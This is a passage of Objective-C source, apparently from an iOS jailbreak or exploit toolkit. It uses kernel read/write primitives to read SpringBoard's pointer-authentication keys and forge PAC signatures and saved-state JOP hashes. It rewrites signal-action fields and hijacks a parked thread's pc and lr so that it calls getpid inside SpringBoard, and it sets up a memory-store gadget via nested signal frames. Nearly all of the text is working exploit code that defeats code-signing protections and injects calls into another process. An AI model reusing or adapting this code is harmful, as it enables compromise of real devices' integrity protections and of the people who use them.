        (parkSignal & 1 ? UINT64_C(0x00000000ffffffff) :
                          UINT64_C(0xffffffff00000000));
    armedField[6] = originalField[6] &
        ~((uint64_t)signalBits << 32);
    armedField[7] = originalField[7] | signalBits;
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"saved-state arm field %u", index])) {
            goto cleanup;
        }
        writtenFields = index + 1;
    }
    if (!RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                            @"signal-state-arm")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE PARK_READY pid=%d host_signal=%d window_s=%d pause=0x%016llx trampoline=0x%016llx",
        targetPID, parkSignal, RCHostWindowSeconds, targetPause,
        targetTrampoline);
    sleep(RCHostWindowSeconds);
    parkDeliveryMayHaveOccurred = YES;

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"park window")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    if (!RCReadPointer(listHead, &currentThread, &operationError,
                       @"saved-state parked first thread")) goto cleanup;
    for (unsigned traversed = 0; traversed < 64; ++traversed) {
        uint64_t stateAddress = 0, nextThread = 0;
        RCDuoSavedStateHead stateHead = {0};
        RCDuoSavedStateTail stateTail = {0};
        if (RCReadSavedStateSparse(currentThread, &stateAddress,
                                   &stateHead, &stateTail, NULL,
                                   @"saved-state parked candidate")) {
            uint64_t pc = stateTail.pc & kDuoUserVAMask;
            uint64_t lr = stateTail.lr & kDuoUserVAMask;
            RCLog(logger,
                @"RC DUO SIGNAL_STATE PARK_SAMPLE thread=0x%016llx pc=0x%016llx lr=0x%016llx",
                currentThread, pc, lr);
            if ((pc >= targetPause && pc < targetPause + 0x200) ||
                (lr >= targetPause && lr < targetPause + 0x200)) {
                ++parkedCount;
                parkedThread = currentThread;
                parkedState = stateAddress;
                parkedHead = stateHead;
                parkedTail = stateTail;
            }
        }
        if (!RCReadPointer(currentThread + o->thread_task_threads,
                           &nextThread, NULL,
                           @"saved-state parked next thread") ||
            nextThread == listHead || nextThread == currentThread) break;
        currentThread = nextThread;
    }
    if (parkedCount != 1) {
        operationError = RCError(215, [NSString stringWithFormat:
            @"expected one parked signal thread, found %u", parkedCount]);
        goto cleanup;
    }
    targetParked = YES;
    uint64_t parkedRopKey = 0, parkedJopKey = 0;
    if (!RCRead64(parkedThread + o->thread_rop_pid, &parkedRopKey,
                  &operationError, @"parked thread ROP key") ||
        !RCRead64(parkedThread + o->thread_jop_pid, &parkedJopKey,
                  &operationError, @"parked thread JOP key") ||
        parkedRopKey != targetRopKey || parkedJopKey != targetJopKey ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[16]),
                  &originalX16, &operationError,
                  @"parked saved-state x16") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[17]),
                  &originalX17, &operationError,
                  @"parked saved-state x17") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, jophash),
                  &originalJOPHash, &operationError,
                  @"parked saved-state JOP hash")) {
        if (!operationError) operationError = RCError(216,
            @"parked thread key/state validation failed");
        goto cleanup;
    }

    RCDuoJOPHashInputs originalHashInputs = {
        /* thread_machine_user_state is a tagged access pointer.  The signing
         * routine receives the canonical ARM_SAVED_STATE64 pointer in x0. */
        .savedState = RCCanonicalize(parkedState),
        .pc = parkedTail.pc,
        .cpsr = parkedTail.cpsr,
        .lr = parkedTail.lr,
        .x16 = originalX16,
        .x17 = originalX17,
    };
    RCDuoJOPHashInputs callHashInputs = originalHashInputs;
    callHashInputs.pc = targetGetpid;
    callHashInputs.lr = targetPause;
    uint64_t signedCanaryFirst = 0, signedCanarySecond = 0;
    uint64_t computedOriginalHash = 0, callJOPHash = 0;
    if (!RCComputePACAndJOPHashes(
            &stateSigner,
            UINT64_C(0x401), UINT64_C(0x7481000000000000),
            UINT64_C(0x501), UINT64_C(0x77d3000000000000),
            &originalHashInputs, &callHashInputs,
            &signedCanaryFirst, &signedCanarySecond,
            &computedOriginalHash, &callJOPHash,
            &operationError) ||
        computedOriginalHash != originalJOPHash) {
        RCLog(logger,
            @"RC DUO SIGNAL_STATE HASH_MISMATCH access_state=0x%016llx canonical_state=0x%016llx pc=0x%016llx cpsr=0x%08llx lr=0x%016llx x16=0x%016llx x17=0x%016llx stored=0x%016llx computed=0x%016llx",
            parkedState, originalHashInputs.savedState,
            originalHashInputs.pc, originalHashInputs.cpsr,
            originalHashInputs.lr, originalHashInputs.x16,
            originalHashInputs.x17, originalJOPHash,
            computedOriginalHash);
        if (!operationError) operationError = RCError(217,
            @"parked saved-state JOP preflight did not match");
        goto cleanup;
    }
    if (!RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, pc),
            targetGetpid, &operationError,
            @"signal-state getpid pc") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, lr),
            targetPause, &operationError,
            @"signal-state getpid lr") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, jophash),
            callJOPHash, &operationError,
            @"signal-state getpid JOP hash") ||
        !RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                            @"signal-state-call")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE CALL_READY pid=%d host_signal=%d window_s=%d thread=0x%016llx state=0x%016llx pc=0x%016llx lr=0x%016llx hash=0x%016llx",
        targetPID, kickSignal, RCHostWindowSeconds, parkedThread,
        parkedState, targetGetpid, targetPause, callJOPHash);
    sleep(RCHostWindowSeconds);

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"call window")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t resultState = 0;
    RCDuoSavedStateHead resultHead = {0};
    RCDuoSavedStateTail resultTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &resultState,
                                &resultHead, &resultTail,
                                &operationError,
                                @"saved-state getpid result") ||
        resultState != parkedState ||
        (!(((resultTail.pc & kDuoUserVAMask) >= targetPause &&
            (resultTail.pc & kDuoUserVAMask) < targetPause + 0x200) ||
           ((resultTail.lr & kDuoUserVAMask) >= targetPause &&
            (resultTail.lr & kDuoUserVAMask) < targetPause + 0x200))) ||
        (pid_t)resultHead.x0 != targetPID) {
        if (!operationError) operationError = RCError(219,
            [NSString stringWithFormat:
                @"saved-state getpid did not repark with pid %d: state=0x%016llx pc=0x%016llx x0=0x%016llx",
                targetPID, resultState, resultTail.pc, resultHead.x0]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_STATE CALL_RESULT function=getpid value=%llu expected=%d reparked=1",
        resultHead.x0, targetPID);

    if (!RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, x[0]),
            parkedHead.x0, &operationError,
            @"signal-state restore x0") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, x[16]),
            originalX16, &operationError,
            @"signal-state restore x16") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, x[17]),
            originalX17, &operationError,
            @"signal-state restore x17") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, lr),
            parkedTail.lr, &operationError,
            @"signal-state restore lr") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, pc),
            parkedTail.pc, &operationError,
            @"signal-state restore pc") ||
        !RCWriteSavedStateWord(
            parkedState + offsetof(RCDuoSavedState64, jophash),
            originalJOPHash, &operationError,
            @"signal-state restore JOP hash") ||
        !RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                            @"signal-state-release")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE RELEASE_READY pid=%d host_signal=%d window_s=%d restored_pc=0x%016llx restored_lr=0x%016llx",
        targetPID, kickSignal, RCHostWindowSeconds,
        parkedTail.pc, parkedTail.lr);
    sleep(RCHostWindowSeconds);

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"release window")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t releasedState = 0;
    RCDuoSavedStateHead releasedHead = {0};
    RCDuoSavedStateTail releasedTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &releasedState,
                                &releasedHead, &releasedTail,
                                &operationError,
                                @"saved-state released thread")) {
        goto cleanup;
    }
    uint64_t releasedPC = releasedTail.pc & kDuoUserVAMask;
    uint64_t releasedLR = releasedTail.lr & kDuoUserVAMask;
    released = !((releasedPC >= targetPause &&
                  releasedPC < targetPause + 0x200) ||
                 (releasedLR >= targetPause &&
                  releasedLR < targetPause + 0x200));
    if (!released) {
        operationError = RCError(221,
            @"saved-state thread remained parked after release kick");
        goto cleanup;
    }
    for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
        if (!RCWriteSavedStateWord(fieldAddress[index],
                                   originalField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"saved-state restore field %d",
                                       index])) goto cleanup;
    }
    writtenFields = 0;
    targetParked = NO;
    passed = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_STATE PASS function=getpid pid=%d released=1 fields_restored=1",
        targetPID);

cleanup:
    if (localActionInstalled)
        (void)sigaction(kickSignal, &oldLocalAction, NULL);
    if (MACH_PORT_VALID(actionSigner.thread) ||
        actionSigner.cooperativeCreated)
        RCDestroyPACSigner(&actionSigner);
    if (MACH_PORT_VALID(stateSigner.thread) ||
        stateSigner.cooperativeCreated)
        RCDestroyPACSigner(&stateSigner);
    if (writtenFields) {
        BOOL sameTarget = RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc, NULL,
            @"cleanup");
        if (!sameTarget) {
            writtenFields = 0;
        } else if ((!parkDeliveryMayHaveOccurred && !targetParked) ||
                   released) {
            BOOL restored = YES;
            for (int index = (int)writtenFields - 1;
                 index >= 0; --index) {
                restored = RCWriteSavedStateWord(
                    fieldAddress[index], originalField[index], NULL,
                    @"saved-state cleanup signal field") && restored;
            }
            if (restored) writtenFields = 0;
        } else {
            RCLog(logger,
                @"RC DUO SIGNAL_STATE RETAINED parked=%d delivery_ambiguous=%d fields=%u restart_required=1",
                targetParked, !targetParked, writtenFields);
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError)
            operationError = RCError(endStatus,
                @"saved-state signal bulk cleanup failed");
    }
    RCLog(logger,
        @"RC DUO SIGNAL_STATE SUMMARY result=%@ elapsed_ms=%.3f parked=%d released=%d fields_pending=%u error=%@",
        passed ? @"PASS" : @"FAIL",
        (CFAbsoluteTimeGetCurrent() - started) * 1000.0,
        targetParked, released, writtenFields,
        operationError.localizedDescription ?: @"none");
    if (!passed && error) *error = operationError ?: RCError(222,
        @"saved-state signal getpid proof failed");
    return passed && writtenFields == 0;
}

BOOL krw_duo_signal_saved_state_getpid_probe(krw_log_block_t logger,
                                               NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(209,
            @"signal-frame call requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 10,
        RCHostWindowSeconds = 8,
        RCStoreCrashGraceUsec = 2000000,
        RCSigtrampAuthenticatedCallOffset = 0x34,
        /* The signal frame starts at an address that is 8 mod 16, so the
         * 16-byte-aligned mcontext follows the 0x38-byte ucontext directly.
         * arm_thread_state64.pc is then 0x110 bytes into that mcontext. */
        RCSignalContextPCOffset = 0x148,
    };
    /* Exact libsystem_pthread interior leaf: STR X10,[X9]; RET.  X9/X10 are
     * outside the saved-state JOP hash (which binds X16/X17) and signal
     * delivery leaves them as interrupted registers. */
    const uint64_t unslidStoreX10ToX9 = UINT64_C(0x1805382cc);
    const uint64_t unslidReparkPause = UINT64_C(0x187e66c54);
    const int gateSignal = SIGALRM;
    const int releaseSignal = SIGUSR1;
    const int parkSignal = SIGUSR2;
    const uint32_t gateBit = UINT32_C(1) << (gateSignal - 1);
    const uint32_t releaseBit = UINT32_C(1) << (releaseSignal - 1);
    const uint32_t parkBit = UINT32_C(1) << (parkSignal - 1);
    const uint32_t signalBits = gateBit | releaseBit | parkBit;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    RCDuoPACSigner signer;
    RCDuoPACSigner storeSigner;
    RCInitializePACSigner(&signer);
    RCInitializePACSigner(&storeSigner);
    BOOL storeRepark = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-signal-frame-store-repark"];
    struct sigaction oldLocalAction = {0};
    BOOL localActionInstalled = NO, sessionOpen = NO;
    BOOL parkDeliveryMayHaveOccurred = NO;
    BOOL targetParked = NO, released = NO, passed = NO;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, firstThread = 0;
    RCDuoProcBSDInfo initialIdentity = {0};
    const RCDuoProcBSDInfo *expectedIdentity = NULL;
    uint64_t parkedThread = 0, parkedState = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetPause = 0, targetGetpid = 0, targetTrampoline = 0;
    uint64_t targetStore = 0, targetRepark = 0;
    uint64_t signedPause = 0, signedGetpid = 0, signedStore = 0;
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    uint64_t outerX4 = 0, outerX5 = 0, outerX8 = 0;
    uint64_t outerX19 = 0, outerX20 = 0, outerX21 = 0;
    uint64_t nestedX4 = 0, nestedX5 = 0, nestedX8 = 0;
    uint64_t nestedX19 = 0, nestedX20 = 0, nestedX21 = 0;
    unsigned writtenFields = 0, parkedCount = 0;
    RCDuoSavedStateHead parkedHead = {0};
    RCDuoSavedStateTail parkedTail = {0};
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(210,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"signal-frame bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal-frame target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCReadPointer(targetTask + o->task_threads, &firstThread,
                       &operationError, @"signal-frame first thread") ||
        !RCRead64(firstThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"signal-frame target ROP key") ||
        !RCRead64(firstThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"signal-frame target JOP key") ||
        (targetRopKey | targetJopKey) == 0) {
        if (!operationError) operationError = RCError(211,
            @"signal-frame target validation failed");
        goto cleanup;
    }
    int identityError = 0;
    if (RCReadProcessIdentity(targetPID, &initialIdentity,
                              &identityError)) {
        if (!RCProcessIdentityIsLiveSpringBoard(&initialIdentity, NULL)) {
            operationError = RCError(211,
                @"signal-frame target process identity did not match SpringBoard");
            goto cleanup;
        }
        expectedIdentity = &initialIdentity;
    } else if (!RCVerifyLiveSpringBoardIdentity(
                   targetPID, NULL, &operationError,
                   @"signal-frame initial")) {
        goto cleanup;
    }

    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(gateSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"local SIGALRM probe failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t localTrampolineRaw = 0;
    if (!RCRead64(selfProc + o->proc_sigacts +
                      RCSignalTrampolineOffset +
                      gateSignal * sizeof(uint64_t),
                  &localTrampolineRaw, &operationError,
                  @"signal-frame local trampoline")) goto cleanup;
    if (sigaction(gateSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"local SIGALRM probe restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    uint64_t localPause = (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    uint64_t localGetpid = (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    uint64_t localTrampoline = localTrampolineRaw & kDuoUserVAMask;
    intptr_t pauseSlide = 0, getpidSlide = 0, trampolineSlide = 0;
    uint32_t targetSlide = 0;
    if (!localPause || !localGetpid || !localTrampoline ||
        !RCDyldSlideForAddress(pauseSymbol, &pauseSlide) ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        !RCDyldSlideForAddress(
            (const void *)(uintptr_t)localTrampoline, &trampolineSlide) ||
        pauseSlide < 0 || pauseSlide != getpidSlide ||
        pauseSlide != trampolineSlide ||
        (uint64_t)pauseSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"signal-frame target cache slide")) {
        if (!operationError) operationError = RCError(212,
            @"signal-frame shared-cache translation failed");
        goto cleanup;
    }
    targetPause = localPause - (uint64_t)pauseSlide + targetSlide;
    targetGetpid = localGetpid - (uint64_t)getpidSlide + targetSlide;
    targetTrampoline = localTrampoline - (uint64_t)trampolineSlide +
        targetSlide;
    targetStore = unslidStoreX10ToX9 + targetSlide;
    targetRepark = unslidReparkPause + targetSlide;
    uint64_t targetAuthenticatedCall = targetTrampoline +
        RCSigtrampAuthenticatedCallOffset;
    if (!targetPause || targetPause > kDuoUserVAMask ||
        !targetGetpid || targetGetpid > kDuoUserVAMask ||
        !targetTrampoline || targetTrampoline > kDuoUserVAMask ||
        !targetStore || targetStore > kDuoUserVAMask ||
        !targetRepark || targetRepark > kDuoUserVAMask ||
        targetAuthenticatedCall > kDuoUserVAMask) {
        operationError = RCError(212,
            @"translated signal-frame addresses were invalid");
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &signer, &operationError) ||
        !RCExecutePACSigner(&signer,
                            targetPause, 0, targetGetpid, 0,
                            &signedPause, &signedGetpid,
                            &operationError)) goto cleanup;
    RCDestroyPACSigner(&signer);
    if (storeRepark) {
        uint64_t signedUnused = 0;
        if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                                &storeSigner, &operationError) ||
            !RCExecutePACSigner(&storeSigner,
                                targetStore, 0, targetGetpid, 0,
                                &signedStore, &signedUnused,
                                &operationError)) goto cleanup;
        RCDestroyPACSigner(&storeSigner);
    }

    uint64_t targetSigacts = targetProc + o->proc_sigacts;
    fieldAddress[0] = targetSigacts + gateSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + releaseSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + parkSignal * sizeof(uint64_t);
    fieldAddress[3] = targetSigacts + RCSignalTrampolineOffset +
        gateSignal * sizeof(uint64_t);
    fieldAddress[4] = targetSigacts + RCSignalTrampolineOffset +
        releaseSignal * sizeof(uint64_t);
    fieldAddress[5] = targetSigacts + RCSignalTrampolineOffset +
        parkSignal * sizeof(uint64_t);
    fieldAddress[6] = targetSigacts + RCSignalCatchMaskOffset +
        (gateSignal & ~1) * sizeof(uint32_t);
    fieldAddress[7] = targetSigacts + RCSignalCatchMaskOffset +
        (releaseSignal & ~1) * sizeof(uint32_t);
    fieldAddress[8] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[9] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"signal-frame field %u", index])) goto cleanup;
    }
    if (originalField[0] || originalField[1] || originalField[2] ||
        originalField[3] || originalField[4] || originalField[5] ||
        (originalField[8] & ((uint64_t)signalBits << 32)) != 0 ||
        ((uint32_t)originalField[9] & signalBits) != 0) {
        operationError = RCError(213,
            @"SpringBoard signal-frame slots were already occupied");
        goto cleanup;
    }
    armedField[0] = signedPause;
    /* Keep a valid returning action until the exact destination is known. */
    armedField[1] = signedGetpid;
    armedField[2] = signedPause;
    armedField[3] = targetTrampoline;
    armedField[4] = targetTrampoline;
    armedField[5] = targetTrampoline;
    armedField[6] = originalField[6] &
        (gateSignal & 1 ? UINT64_C(0x00000000ffffffff) :
                          UINT64_C(0xffffffff00000000));
    /* SIGUSR1/SIGUSR2 share this aligned pair; clear both action masks. */
    armedField[7] = 0;
    armedField[8] = originalField[8] &
        ~((uint64_t)signalBits << 32);
    armedField[9] = originalField[9] | signalBits;
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal-frame arm field %u",
                                       index])) goto cleanup;
        writtenFields = index + 1;
    }
    if (!RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                            @"signal-frame-arm")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME PARK_READY pid=%d host_signal=%d window_s=%d pause=0x%016llx trampoline=0x%016llx",
        targetPID, parkSignal, RCHostWindowSeconds, targetPause,
        targetTrampoline);
    parkDeliveryMayHaveOccurred = YES;
    BOOL outerObserved = NO;
    CFAbsoluteTime parkDeadline = CFAbsoluteTimeGetCurrent() +
        RCHostWindowSeconds;
    while (CFAbsoluteTimeGetCurrent() < parkDeadline) {
        if (!RCVerifyLiveSpringBoardIdentity(
                targetPID, expectedIdentity, &operationError,
                @"signal-frame park poll")) {
            writtenFields = 0;
            targetParked = NO;
            goto cleanup;
        }
        uint64_t pollState = 0;
        RCDuoSavedStateHead pollHead = {0};
        RCDuoSavedStateTail pollTail = {0};
        if (RCReadSavedStateSparse(firstThread, &pollState,
                                   &pollHead, &pollTail, NULL,
                                   @"signal-frame park poll")) {
            uint64_t pollPC = pollTail.pc & kDuoUserVAMask;
            uint64_t pollLR = pollTail.lr & kDuoUserVAMask;
            if ((pollPC >= targetPause &&
                 pollPC < targetPause + 0x200) ||
                (pollLR >= targetPause &&
                 pollLR < targetPause + 0x200)) {
                outerObserved = YES;
                break;
            }
        }
        usleep(50000);
    }
    if (!outerObserved) {
        operationError = RCError(215,
            @"host park signal was not observed before the deadline");
        goto cleanup;
    }

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"signal-frame park")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    if (!RCReadPointer(listHead, &currentThread, &operationError,
                       @"signal-frame first parked thread")) goto cleanup;
    for (unsigned traversed = 0; traversed < 64; ++traversed) {
        uint64_t stateAddress = 0, nextThread = 0;
        RCDuoSavedStateHead stateHead = {0};
        RCDuoSavedStateTail stateTail = {0};
        if (RCReadSavedStateSparse(currentThread, &stateAddress,
                                   &stateHead, &stateTail, NULL,
                                   @"signal-frame park candidate")) {
            uint64_t pc = stateTail.pc & kDuoUserVAMask;
            uint64_t lr = stateTail.lr & kDuoUserVAMask;
            if ((pc >= targetPause && pc < targetPause + 0x200) ||
                (lr >= targetPause && lr < targetPause + 0x200)) {
                ++parkedCount;
                parkedThread = currentThread;
                parkedState = stateAddress;
                parkedHead = stateHead;
                parkedTail = stateTail;
            }
        }
        if (!RCReadPointer(currentThread + o->thread_task_threads,
                           &nextThread, NULL,
                           @"signal-frame next parked thread") ||
            nextThread == listHead || nextThread == currentThread) break;
        currentThread = nextThread;
    }
    if (parkedCount != 1) {
        operationError = RCError(215, [NSString stringWithFormat:
            @"expected one parked signal thread, found %u", parkedCount]);
        goto cleanup;
    }
    targetParked = YES;
    uint64_t parkedRopKey = 0, parkedJopKey = 0;
    if (!RCRead64(parkedThread + o->thread_rop_pid, &parkedRopKey,
                  &operationError, @"signal-frame parked ROP key") ||
        !RCRead64(parkedThread + o->thread_jop_pid, &parkedJopKey,
                  &operationError, @"signal-frame parked JOP key") ||
        parkedRopKey != targetRopKey || parkedJopKey != targetJopKey ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[4]),
                  &outerX4, &operationError, @"signal-frame outer x4") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[5]),
                  &outerX5, &operationError, @"signal-frame outer x5") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[8]),
                  &outerX8, &operationError, @"signal-frame outer x8") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[19]),
                  &outerX19, &operationError, @"signal-frame outer x19") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[20]),
                  &outerX20, &operationError, @"signal-frame outer x20") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[21]),
                  &outerX21, &operationError, @"signal-frame outer x21")) {
        if (!operationError) operationError = RCError(216,
            @"outer signal frame validation failed");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME OUTER thread=0x%016llx state=0x%016llx sp=0x%016llx ucontext=0x%016llx token=0x%016llx x19=0x%016llx x20=0x%016llx x21=0x%016llx",
        parkedThread, parkedState, parkedTail.sp, outerX4, outerX5,
        outerX19, outerX20, outerX21);
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME NEST_READY pid=%d host_signal=%d window_s=%d",
        targetPID, gateSignal, RCHostWindowSeconds);
    BOOL nestedObserved = NO;
    CFAbsoluteTime nestDeadline = CFAbsoluteTimeGetCurrent() +
        RCHostWindowSeconds;
    while (CFAbsoluteTimeGetCurrent() < nestDeadline) {
        if (!RCVerifyLiveSpringBoardIdentity(
                targetPID, expectedIdentity, &operationError,
                @"signal-frame nest poll")) {
            writtenFields = 0;
            targetParked = NO;
            goto cleanup;
        }
        uint64_t pollState = 0, pollX20 = 0;
        RCDuoSavedStateHead pollHead = {0};
        RCDuoSavedStateTail pollTail = {0};
        if (RCReadSavedStateSparse(parkedThread, &pollState,
                                   &pollHead, &pollTail, NULL,
                                   @"signal-frame nest poll") &&
            RCRead64(pollState + offsetof(RCDuoSavedState64, x[20]),
                     &pollX20, NULL, @"signal-frame nest poll x20")) {
            uint64_t pollPC = pollTail.pc & kDuoUserVAMask;
            uint64_t pollLR = pollTail.lr & kDuoUserVAMask;
            BOOL pollPaused =
                (pollPC >= targetPause && pollPC < targetPause + 0x200) ||
                (pollLR >= targetPause && pollLR < targetPause + 0x200);
            if (pollPaused && pollX20 != outerX20) {
                nestedObserved = YES;
                break;
            }
        }
        usleep(50000);
    }
    if (!nestedObserved) {
        operationError = RCError(217,
            @"host nested signal was not observed before the deadline");
        goto cleanup;
    }

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"signal-frame nested park")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t nestedState = 0;
    RCDuoSavedStateHead nestedHead = {0};
    RCDuoSavedStateTail nestedTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &nestedState,
                                &nestedHead, &nestedTail,
                                &operationError,
                                @"signal-frame nested state") ||
        nestedState != parkedState ||
        !((((nestedTail.pc & kDuoUserVAMask) >= targetPause &&
             (nestedTail.pc & kDuoUserVAMask) < targetPause + 0x200) ||
            ((nestedTail.lr & kDuoUserVAMask) >= targetPause &&
             (nestedTail.lr & kDuoUserVAMask) < targetPause + 0x200))) ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[4]),
                  &nestedX4, &operationError, @"signal-frame nested x4") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[5]),
                  &nestedX5, &operationError, @"signal-frame nested x5") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[8]),
                  &nestedX8, &operationError, @"signal-frame nested x8") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[19]),
                  &nestedX19, &operationError, @"signal-frame nested x19") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[20]),
                  &nestedX20, &operationError, @"signal-frame nested x20") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[21]),
                  &nestedX21, &operationError, @"signal-frame nested x21") ||
        !nestedX19 || !nestedX20 || !nestedX21 ||
        nestedX20 == outerX20) {
        if (!operationError) operationError = RCError(217,
            @"nested signal frame validation failed");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME NESTED sp=0x%016llx ucontext=0x%016llx token=0x%016llx x19=0x%016llx x20=0x%016llx x21=0x%016llx",
        nestedTail.sp, nestedX4, nestedX5,
        nestedX19, nestedX20, nestedX21);

    uint64_t nestedContextPC = 0;
    if (storeRepark) {
        nestedContextPC = nestedX20 + RCSignalContextPCOffset;
        if (nestedContextPC < nestedX20 ||
            nestedContextPC < nestedTail.sp ||
            nestedContextPC + sizeof(uint64_t) > outerX20) {
            operationError = RCError(218,
                @"nested signal context PC slot was outside the active frame");
            goto cleanup;
        }
    }
    if ((storeRepark && !RCWriteSavedStateWord(
